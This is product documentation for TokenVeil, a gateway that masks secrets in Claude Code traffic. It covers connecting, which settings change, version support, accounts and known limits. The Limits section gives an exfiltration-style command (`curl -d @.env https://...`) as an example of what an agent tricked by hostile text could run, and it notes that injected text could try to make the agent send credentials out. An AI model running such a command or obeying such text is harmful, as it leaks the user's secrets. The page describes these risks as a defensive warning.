# Claude Code

Claude Code works as before. TokenVeil replaces sensitive values in everything it sends to the model, and puts them back in what it receives.

## Connect

**At work**, there is nothing to install. Open TokenVeil, then Settings, Claude Code and Codex: create a key, and paste the command of the page in a terminal.

```sh
curl -fsSL https://tokenveil.example.com/connect/claude-code.sh | sh      # macOS, Linux
irm https://tokenveil.example.com/connect/claude-code.ps1 | iex           # Windows, in PowerShell
```

The script asks for the key without showing it, checks it with your server, and only then changes your settings. You need no Anthropic account: your company's contract is used. To read it first, open its address in a browser. Ask a question in Claude Code: it appears in Settings, Activity.

The page also gives the command that puts everything back, `disconnect` instead of `connect` in the address. Your settings return exactly as they were. If you edited them in the meantime, your edits stay.

**On your own machine, without a server**, with your own Anthropic account. This is the only case that needs the `tokenveil` program: something must replace the sensitive values, and no server does it for you.

```sh
tokenveil gateway          # leave it running
tokenveil setup claude-code
```

Then check, and use `claude` as usual:

```sh
tokenveil status           # Claude Code: protected by ...
```

`tokenveil uninstall claude-code` undoes it in the same way. The program can also connect you to a company server, with `tokenveil setup claude-code https://tokenveil.example.com`: the result is the same.

## What the setup changes

Only `~/.claude/settings.json`, or the one in `CLAUDE_CONFIG_DIR`. Your comments and other settings stay. Files written next to it, readable by you only: at work `tokenveil.key`, and your original settings in `tokenveil-before` and `tokenveil-written` (script) or `tokenveil-backup.json` (program). `tokenveil setup --dry-run` lists every change with its reason.

| Setting | Why |
|---|---|
| `env.ANTHROPIC_BASE_URL` | model calls go to TokenVeil |
| `apiKeyHelper` (company) | sends your TokenVeil key |
| three credential variables set to `""` (company) | a forgotten personal key or token is never used instead |
| `env.CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC` (company) | some versions also send your TokenVeil key to Anthropic's own site. This also turns off background updates, see below |
| `customHeadersHelper` (personal) | adds your TokenVeil key next to your own login |
| telemetry, error reports, feedback, artifacts, claude.ai connectors off, `skipWebFetchPreflight` | these go straight to Anthropic, some with real content |

## Versions and updates

| You use | Minimum version |
|---|---|
| The company contract, or a local gateway | 2.1.133, the oldest one tested |
| A personal account through a company server | 2.1.341. Older versions ignore `customHeadersHelper`: the script refuses to connect them, and TokenVeil refuses their requests with that reason |
| [Managed settings](lockdown.md) | 2.1.285, for `allowedProviders` |

**With the company contract, Claude Code no longer updates itself.** The setting that keeps your TokenVeil key away from Anthropic's site also stops the background updates, and there is no separate switch for the two. A version left alone misses security fixes, so choose one:

- update by hand from time to time: `claude update` still works;
- let your company deploy the versions, with the tool that installs your other software.

A personal account and a local gateway keep the automatic updates.

Tested from 2.1.133 to 2.1.353, on Linux. On Windows, the script was run with PowerShell 7 on Linux only, and no client was started there. Nothing was run on macOS.

## Accounts

| Account | Supported |
|---|---|
| Company contract | Yes, the normal path at work |
| Your own Anthropic API key | Yes: local gateway, or through the server if your administrator allows it: the script then asks who pays |
| Your own Claude subscription (Pro, Max) | Works, with the same conditions. Read below |
| Bedrock, Vertex or Foundry set up in Claude Code itself | No. These ignore the gateway, and `tokenveil status` reports them |

**Subscriptions.** You sign in with Claude Code's own login. TokenVeil only forwards that credential to Anthropic: it never asks for it or stores it. Anthropic documents [a gateway used while signed in](https://code.claude.com/docs/en/llm-gateway), and its [legal page](https://code.claude.com/docs/en/legal-and-compliance) forbids third parties to "collect, store, or intermediate Claude.ai credentials". For one developer on one machine we consider this fine. For a server run by an employer it is a grey area: ask Anthropic, or use the company contract. This is our reading on 2026-12-18, not legal advice.

If your administrator does not allow personal accounts, Claude Code shows the reason and nothing is sent.

## Limits

- **A repository can redirect you.** A project's own `.claude/settings.json` overrides yours, and `claude -p` follows it without a question. Look at `/status` inside a project you do not trust: it shows the address in use. Only [managed settings](lockdown.md) prevent it.
- **Credentials stay masked in commands.** A password or key is put back when Claude edits a file, not in shell commands, web requests or MCP calls, so that a hostile text cannot make Claude send it away. A shell command that contains one is blocked, with the reason. It should read the value from a file or a variable instead.
- **Commands still run on your machine.** An agent tricked into running `curl -d @.env https://...` sends the real file, and TokenVeil does not see it. Keep Claude Code's permission questions on, or use [lockdown](lockdown.md).
- **Web search** runs at Anthropic, with the query after masking.
- **Local history is not masked.** `~/.claude/projects` holds real values, as before.
- With a claude.ai login left on the machine, Claude Code still calls `api.anthropic.com` for account settings, with that login. We found no project content in it.
- When the gateway is stopped, Claude Code retries for several minutes before it reports an error. It never goes to Anthropic directly.
